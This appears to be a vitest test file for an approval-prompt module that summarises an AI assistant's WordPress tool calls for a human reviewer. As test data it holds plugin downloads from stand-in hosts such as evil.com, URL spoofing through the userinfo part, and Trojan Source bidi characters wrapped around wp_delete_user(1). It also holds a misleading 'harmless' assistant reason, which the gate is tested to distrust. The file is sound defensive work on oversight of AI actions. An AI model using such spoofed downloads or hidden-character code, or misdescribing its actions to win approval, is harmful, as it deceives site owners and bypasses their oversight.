import { describe, expect, it } from 'vitest';
import { codeIsFragment, deriveGateSummary, detectPlugins, externalHosts, gateCode, gateCodeRaw, neutralisedCount, isCodeLine, neutraliseCode, isReasonLine } from './gateSummary';

const gate = (lines: Array<{ label: string; value: string }> = [], headline = 'Run code', category = 'code-exec') => ({
  nonce: 'n', headline, title: 't', category, irreversible: false, lines,
});
const INSTALL = `require_once ABSPATH . 'wp-admin/includes/plugin.php';
$file = 'elementor/elementor.php';
$api = plugins_api('plugin_information', array('slug' => 'elementor'));
$u = new Plugin_Upgrader(new Automatic_Upgrader_Skin()); $u->install($api->download_link);
activate_plugin($file);`;

describe('deriveGateSummary', () => {
  it('plain PHP snippet: no headline falls back to "Runs PHP code"', () => {
    const s = deriveGateSummary('mcp__gate__run_snippet', { code: 'update_option("a", 1);' }, gate([], ''));
    expect(s).toMatchObject({ text: 'Runs PHP code on your site', kind: 'php', detected: null });
  });
  it('keeps the backend headline as the top line, even when the code looks like a plugin install', () => {
    const s = deriveGateSummary('mcp__gate__run_snippet', { code: INSTALL }, gate([], 'Run PHP: set option blogname'));
    expect(s.text).toBe('Run PHP: set option blogname');
    expect(s.kind).toBe('php');
  });
  it('plugin hint is a secondary, labelled "detected" note and never the top line', () => {
    const s = deriveGateSummary('mcp__gate__run_snippet', { code: INSTALL }, gate());
    expect(s.text).toBe('Run code');
    expect(s.detected).toMatch(/^Detected in the code/);
    expect(s.detected).toContain('installs and activates a plugin: elementor');
  });
  it('a decoy slug in a comment can only change the hint, not the headline', () => {
    const s = deriveGateSummary('mcp__gate__run_snippet', { code: "// activate_plugin('akismet/akismet.php');\ndelete_option('x');" }, gate([], 'Run PHP'));
    expect(s.text).toBe('Run PHP');
  });
  it('reads code from the gate Code line when input has none', () => {
    const s = deriveGateSummary('mcp__gate__x', {}, gate([{ label: 'Code', value: "activate_plugin('akismet/akismet.php');" }]));
    expect(s.text).toBe('Run code');
    expect(s.detected).toContain('activates a plugin: akismet');
  });
  it('never trusts the assistant reason over the code', () => {
    const g = gate([
      { label: 'Reason', value: 'Just reading an option, harmless. (assistant-provided)' },
      { label: 'Code', value: INSTALL },
    ]);
    const s = deriveGateSummary('mcp__gate__run_snippet', {}, g);
    expect(s.detected).toContain('installs');
    expect(s.text).not.toMatch(/harmless/);
  });
  it('non-code tools use the backend headline and never show input.content as code', () => {
    expect(deriveGateSummary('mcp__gate__woo_create_refund', {}, gate([], 'Refund 59 USD')).text).toBe('Refund 59 USD');
    expect(gateCode({ content: '<p>hello</p>' }, gate([], 'x', 'content'))).toBe('');
    expect(gateCode({ content: '<p>hello</p>' }, gate())).toBe('');
  });
  it('a non-code-exec gate is not shown as code unless the backend labelled a line Code', () => {
    expect(deriveGateSummary('mcp__gate__wp_cli', { code: 'x' }, gate([], 'Run a command', 'cli')).kind).toBe('generic');
    expect(gateCode({ code: 'x' }, gate([], 'h', 'cli'))).toBe('');
  });
  it('real-shaped backend code-exec gate: the Code block holds the PHP, Snippet stays a normal row', () => {
    const g = gate([
      { label: 'Why you are asked', value: 'writes files; changes the database' },
      { label: 'Snippet', value: '\u201cHeader tweak\u201d (assistant-provided)' },
      { label: 'Purpose (as described by the assistant)', value: 'tidy (assistant-provided)' },
      { label: 'Code', value: "update_option('blogname','x');" },
    ], 'Save PHP that writes files');
    expect(gateCode({}, g)).toBe("update_option('blogname','x');");
    expect(isCodeLine({ label: 'Snippet', value: 'n' })).toBe(false);
    expect(isCodeLine({ label: 'Code', value: 'n' })).toBe(true);
    expect(deriveGateSummary('mcp__gate__wp_create_snippet', {}, g).kind).toBe('php');
  });
  it('input code/new/replace are read like the backend does', () => {
    expect(gateCode({ new: 'a();', replace: 'b();' }, gate())).toContain('a();');
    expect(gateCode({ snippet: 'nope();' }, gate())).toBe('');
  });
  it('download_url alone is not an install; a non-wordpress.org host is flagged', () => {
    expect(detectPlugins("download_url('https://example.com/x.zip')").install).toBe(false);
    expect(externalHosts("download_url('https://evil.example.com/x.zip'); get('https://downloads.wordpress.org/plugin/a.zip')")).toEqual(['evil.example.com']);
    const s = deriveGateSummary('mcp__gate__wp_run_php', { code: "download_url('https://evil.example.com/x.zip');" }, gate());
    expect(s.detected).toContain('non-wordpress.org host: evil.example.com');
    expect(deriveGateSummary('mcp__gate__wp_run_php', { code: "download_url('https://downloads.wordpress.org/plugin/akismet.zip');" }, gate()).detected).toBeNull();
  });
  it('reason lines are classified by label only', () => {
    expect(isReasonLine({ label: 'Reason', value: 'x' })).toBe(true);
    expect(isReasonLine({ label: 'Path', value: '/wp-content/a.php (assistant-provided)' })).toBe(false);
  });
  it('detectPlugins finds download zips', () => {
    expect(detectPlugins("download_url('https://downloads.wordpress.org/plugin/akismet.5.3.zip')").slugs).toEqual(['akismet']);
  });
  it('a money gate whose Code line is a coupon code is not code: generic kind, no code block', () => {
    const g = gate([{ label: 'Code', value: 'SAVE20' }, { label: 'Discount', value: '20%' }], 'Create coupon SAVE20', 'money');
    expect(gateCode({ code: 'SAVE20' }, g)).toBe('');
    expect(deriveGateSummary('mcp__gate__woo_create_coupon', { code: 'SAVE20' }, g)).toMatchObject({ kind: 'generic', text: 'Create coupon SAVE20' });
  });
  it('an older backend with no category still shows the Code line', () => {
    const g = { nonce: 'n', headline: 'h', title: 't', irreversible: false, lines: [{ label: 'Code', value: 'x();' }] } as never;
    expect(gateCode({}, g)).toBe('x();');
    expect(deriveGateSummary('mcp__gate__x', {}, g).kind).toBe('php');
  });
  it('userinfo and protocol-relative URLs are read by their real host', () => {
    expect(externalHosts("download_url('https://downloads.wordpress.org:x@evil.com/p.zip')")).toEqual(['evil.com']);
    expect(externalHosts("download_url('https://downloads.wordpress.org@evil.com/p.zip')")).toEqual(['evil.com']);
    expect(externalHosts("download_url('//evil.com/x.zip')")).toEqual(['evil.com']);
    expect(externalHosts("get('https://downloads.wordpress.org:443/plugin/a.zip'); // see docs")).toEqual([]);
    const s = deriveGateSummary('mcp__gate__wp_run_php', { code: "download_url('https://downloads.wordpress.org:x@evil.com/p.zip');" }, gate());
    expect(s.detected).toContain('evil.com');
  });
  it('replace-only calls are labelled as a fragment', () => {
    expect(codeIsFragment({ search: 'a', replace: 'b();' }, gate())).toBe(true);
    expect(codeIsFragment({ new: 'b();' }, gate())).toBe(true);
    expect(codeIsFragment({ code: 'full();', new: 'b();' }, gate())).toBe(false);
    expect(codeIsFragment({ replace: 'b();' }, gate([], 'h', 'money'))).toBe(false);
  });
});

describe('code neutralisation (mirrors backend clipCode)', () => {
  const hex = (c: number) => `<U+${c.toString(16).toUpperCase().padStart(4, '0')}>`;
  it('Trojan Source example has no live bidi characters', () => {
    const out = gateCode({ code: '<?php /* safe \u202E } \u2066 */ wp_delete_user(1);' }, gate());
    expect(out).toBe('<?php /* safe <U+202E> } <U+2066> */ wp_delete_user(1);');
  });
  it.each([
    ...[0x202a, 0x202b, 0x202c, 0x202d, 0x202e, 0x2066, 0x2067, 0x2068, 0x2069],
    0x200b, 0x200c, 0x200d, 0x2060, 0xfeff, 0x2028, 0x2029,
    0x115f, 0x1160, 0x3164, 0xffa0, 0x034f, 0x17b4,
  ])('U+%i is made visible', (cp) => {
    const out = gateCode({ code: `a${String.fromCodePoint(cp)}b` }, gate());
    expect(out).toBe(`a${hex(cp)}b`);
  });
  it('control chars are stripped, tab/newline kept, CR removed', () => {
    expect(neutraliseCode('a\u0000b\u0007c\u001bd\u007fe\u009f\tf\r\ng')).toBe('abcde\tf\ng');
  });
  it('also applies to the backend Code line (no input)', () => {
    const g = gate([{ label: 'Code', value: 'x\u202Ey' }]);
    expect(gateCode({}, g)).toBe('x<U+202E>y');
  });
  it('plain code is unchanged', () => {
    expect(gateCode({ code: 'update_option("a", 1);' }, gate())).toBe('update_option("a", 1);');
  });
});

describe('externalHosts punctuation before the @', () => {
  it('a ) or other punctuation in the userinfo does not hide the real host', () => {
    expect(externalHosts("download_url('https://downloads.wordpress.org)@evil.com/p.zip')")).toEqual(['evil.com']);
    expect(externalHosts("get('https://downloads.wordpress.org,x;@evil.com/p.zip')")).toEqual(['evil.com']);
  });
  it('trailing punctuation is not part of the host', () => {
    expect(externalHosts('see (https://downloads.wordpress.org/plugin/a.zip).')).toEqual([]);
    expect(externalHosts('curl(https://evil.com/x.zip);')).toEqual(['evil.com']);
  });
});

describe('detection runs on the raw code, display is neutralised', () => {
  const run = (url: string) => deriveGateSummary('mcp__gate__wp_run_php', { code: `download_url('${url}');` }, gate());
  it.each([
    ['bidi before @', 'https://downloads.wordpress.org\u202E@evil.com/p.zip'],
    ['zero width before @', 'https://downloads.wordpress.org\u200B@evil.com/p.zip'],
    ['backslash before @', 'https://downloads.wordpress.org\\@evil.com/p.zip'],
    ['< before @', 'https://downloads.wordpress.org<@evil.com/p.zip'],
    ['> before @', 'https://downloads.wordpress.org>@evil.com/p.zip'],
  ])('%s is flagged as evil.com', (_n, url) => {
    expect(run(url).detected).toContain('evil.com');
  });
  it('an @ after the authority is not flagged', () => {
    expect(run('https://downloads.wordpress.org/plugin/a.zip?x=a@b.c').detected).toBeNull();
    expect(run('https://downloads.wordpress.org/plugin/a.zip#@evil.com').detected).toBeNull();
  });
  it('a plain wordpress.org url is not flagged and html after a host does not break it', () => {
    expect(run('https://downloads.wordpress.org/plugin/a.zip').detected).toBeNull();
    expect(externalHosts('<a href=https://evil.com<br>')).toEqual(['evil.com']);
  });
  it('displayed code is still neutralised', () => {
    expect(gateCode({ code: 'a\u202Eb' }, gate())).toBe('a<U+202E>b');
    expect(gateCodeRaw({ code: 'a\u202Eb' }, gate())).toBe('a\u202Eb');
  });
  it('counts characters changed for display', () => {
    expect(neutralisedCount('plain')).toBe(0);
    expect(neutralisedCount('a\u202Eb\u200Bc\u0007')).toBe(3);
  });
});
